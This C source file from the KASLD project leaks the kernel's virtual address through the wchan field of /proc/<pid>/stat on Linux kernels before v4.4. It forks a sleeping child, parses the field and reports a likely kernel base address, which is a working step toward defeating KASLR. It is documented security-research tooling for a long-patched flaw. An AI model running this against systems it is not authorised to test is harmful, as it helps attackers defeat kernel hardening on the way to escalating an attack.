// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Leak the kernel function a sleeping process waits in, from the wait channel
// ('wchan') field of /proc/<pid>/stat.
//
// Patched in kernel v4.4-rc1~160 on 2015-10-01:
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=b2f73922d119686323f14fbbe46587f863852328
//
// The kernel fills the field in only for a process that is asleep, has a single
// thread, and may be traced by the reader. The component forks a child that
// meets all three: it waits on a pipe, and so sleeps in code that is always
// built into the kernel.
//
// Leak primitive:
//   Data leaked:      kernel function virtual address (wait channel)
//   Kernel subsystem: fs/proc — /proc/<PID>/stat field 35 (wchan)
//   Data structure:   the sleeping task's kernel stack: the innermost return
//                     address outside the scheduler
//   Address type:     virtual (kernel text)
//   Method:           parsed (field 35 of stat file)
//   Patched:          v4.4 (commit b2f73922d119)
//   Status:           fixed in v4.4; the field is a 0/1 flag since
//   Access check:     ptrace_may_access(PTRACE_MODE_READ); a refused reader is
//                     given all ones in place of the address
//   Source: https://elixir.bootlin.com/linux/v4.3/source/fs/proc/array.c
//
// Mitigations:
//   Patched in v4.4 (the field is a flag for every reader). No runtime sysctl
//   can restrict access.
//
// References:
// https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=b2f73922d119686323f14fbbe46587f863852328
// https://www.cr0.org/paper/to-jt-linux-alsr-leak.pdf
// https://marcograss.github.io/security/linux/2016/01/24/exploiting-infoleak-linux-kaslr-bypass.html
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <limits.h>
#include <stdio.h>
#include <string.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

KASLD_EXPLAIN(
    "Reads the wchan (wait channel) field of /proc/<pid>/stat for a child "
    "process that is asleep. Before v4.4 the field held the virtual address "
    "of the kernel function the process was sleeping in, readable for any "
    "process the reader may trace. Fixed in v4.4, where the field became a "
    "0/1 flag.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:live\n"
           "patch:v4.4\n");

/* Fields of /proc/<pid>/stat, numbered from 1 as in proc(5). */
#define STAT_STATE 3
#define STAT_WCHAN 35

/* Find the process state and the wchan field in a line of /proc/<pid>/stat,
 * which is cut up in place. Returns the wchan field, or NULL if the line has
 * none.
 *
 * Field 2 is the command name in parentheses. The name may hold spaces and
 * parentheses of its own, so counting starts after the last ')'. */
static const char *parse_stat(char *line, char *state) {
  char *save = NULL;
  char *rest = strrchr(line, ')');
  if (!rest)
    return NULL;

  int field = STAT_STATE;
  for (char *tok = strtok_r(rest + 1, " \n", &save); tok;
       tok = strtok_r(NULL, " \n", &save), field++) {
    if (field == STAT_STATE)
      *state = tok[0];
    if (field == STAT_WCHAN)
      return tok;
  }
  return NULL;
}

/* State the address in the wchan field of a sleeping process, if it holds one.
 * Returns the component's exit code. */
static int report_wchan(const char *field) {
  if (strcmp(field, "1") == 0) {
    kasld_err("the wchan field is a flag on this kernel, not an address");
    return 0;
  }

  /* Printed when the kernel cannot walk the sleeping process's stack, by
   * kernels with the fix and without it. */
  if (strcmp(field, "0") == 0)
    return kasld_disp_inconclusive("the kernel names no wait channel");

  unsigned long addr;
  if (!kasld_addr_parse(field, 10, &addr, NULL))
    return kasld_disp_inconclusive("the wait channel is not a usable address");

  /* What the kernel starts from, and leaves in place for a reader it refuses.
   */
  if (addr == ULONG_MAX) {
    kasld_err("the wait channel is withheld from this process");
    return KASLD_EXIT_NOPERM;
  }

  /* The child sleeps in the kernel's own code, but the value is only as good as
   * the kernel's walk of its stack. An x86 kernel built without frame pointers
   * can take a word that is not a return address. On x86_32 that word may be a
   * pointer to data in the linear map, which the text window does not exclude,
   * and there the classifier does not vouch for the address either. */
  enum kasld_region region = kasld_addr_classify_code(addr);
  if (region != REGION_KERNEL_TEXT && region != REGION_KERNEL_TEXT_BAND)
    return kasld_disp_inconclusive("the wait channel is not in kernel text");

  kasld_found("leaked wchan address: %lx", addr);
  kasld_info("possible kernel base: %lx", kasld_floor_text_base(addr));
  kasld_result_sample(KASLD_TYPE_VIRT, region, addr, NULL, CONF_PARSED);
  return 0;
}

/* Start a child process that sleeps until `*release` is closed. Returns its
 * process id, or -1 with errno set. */
static pid_t start_sleeper(int *release) {
  int fds[2];
  if (pipe(fds) != 0)
    return -1;

  pid_t child = fork();
  if (child == 0) {
    /* Nothing is ever written. The read returns when the parent's end closes,
     * which it also does if the parent is killed. */
    char c;
    close(fds[1]);
    while (read(fds[0], &c, 1) < 0 && errno == EINTR)
      ;
    _exit(0);
  }

  int err = errno;
  close(fds[0]);
  if (child < 0)
    close(fds[1]);
  else
    *release = fds[1];
  errno = err;
  return child;
}

/* Wake the child and wait for it to exit. */
static void stop_sleeper(pid_t child, int release) {
  close(release);
  while (waitpid(child, NULL, 0) < 0 && errno == EINTR)
    ;
}

/* Read `pid`'s stat line until the process is asleep, for up to a second, and
 * leave its wchan field in `wchan`, pointing into `line`. Returns 0, or the
 * component's exit code if there is no field to read. */
static int read_sleeping_wchan(pid_t pid, char *line, size_t size,
                               const char **wchan) {
  const struct timespec tick = {.tv_nsec = 1000000};
  char path[32];
  snprintf(path, sizeof(path), "/proc/%d/stat", (int)pid);

  for (int i = 0; i < 1000; i++) {
    FILE *f = kasld_fopen(path, "r");
    if (!f) {
      int rc = kasld_exit_for_errno();
      kasld_errno("fopen");
      return rc;
    }
    char *got = fgets(line, (int)size, f);
    fclose(f);

    char state = 0;
    *wchan = got ? parse_stat(line, &state) : NULL;
    if (!*wchan) {
      kasld_err("could not parse %s", path);
      return KASLD_EXIT_UNAVAILABLE;
    }
    if (state == 'S')
      return 0;
    nanosleep(&tick, NULL);
  }
  kasld_err("the child process did not go to sleep");
  return KASLD_EXIT_UNAVAILABLE;
}

int main(void) {
  if (kasld_skip_live_probe("wchan"))
    return 0;

  kasld_info("checking the 'wchan' field of a sleeping child process ...");

  int release = -1;
  pid_t child = start_sleeper(&release);
  if (child < 0) {
    int rc = kasld_exit_for_errno();
    kasld_errno("could not start a child process");
    return rc;
  }

  char line[1024];
  const char *wchan = NULL;
  int rc = read_sleeping_wchan(child, line, sizeof(line), &wchan);
  stop_sleeper(child, release);

  return rc ? rc : report_wchan(wchan);
}
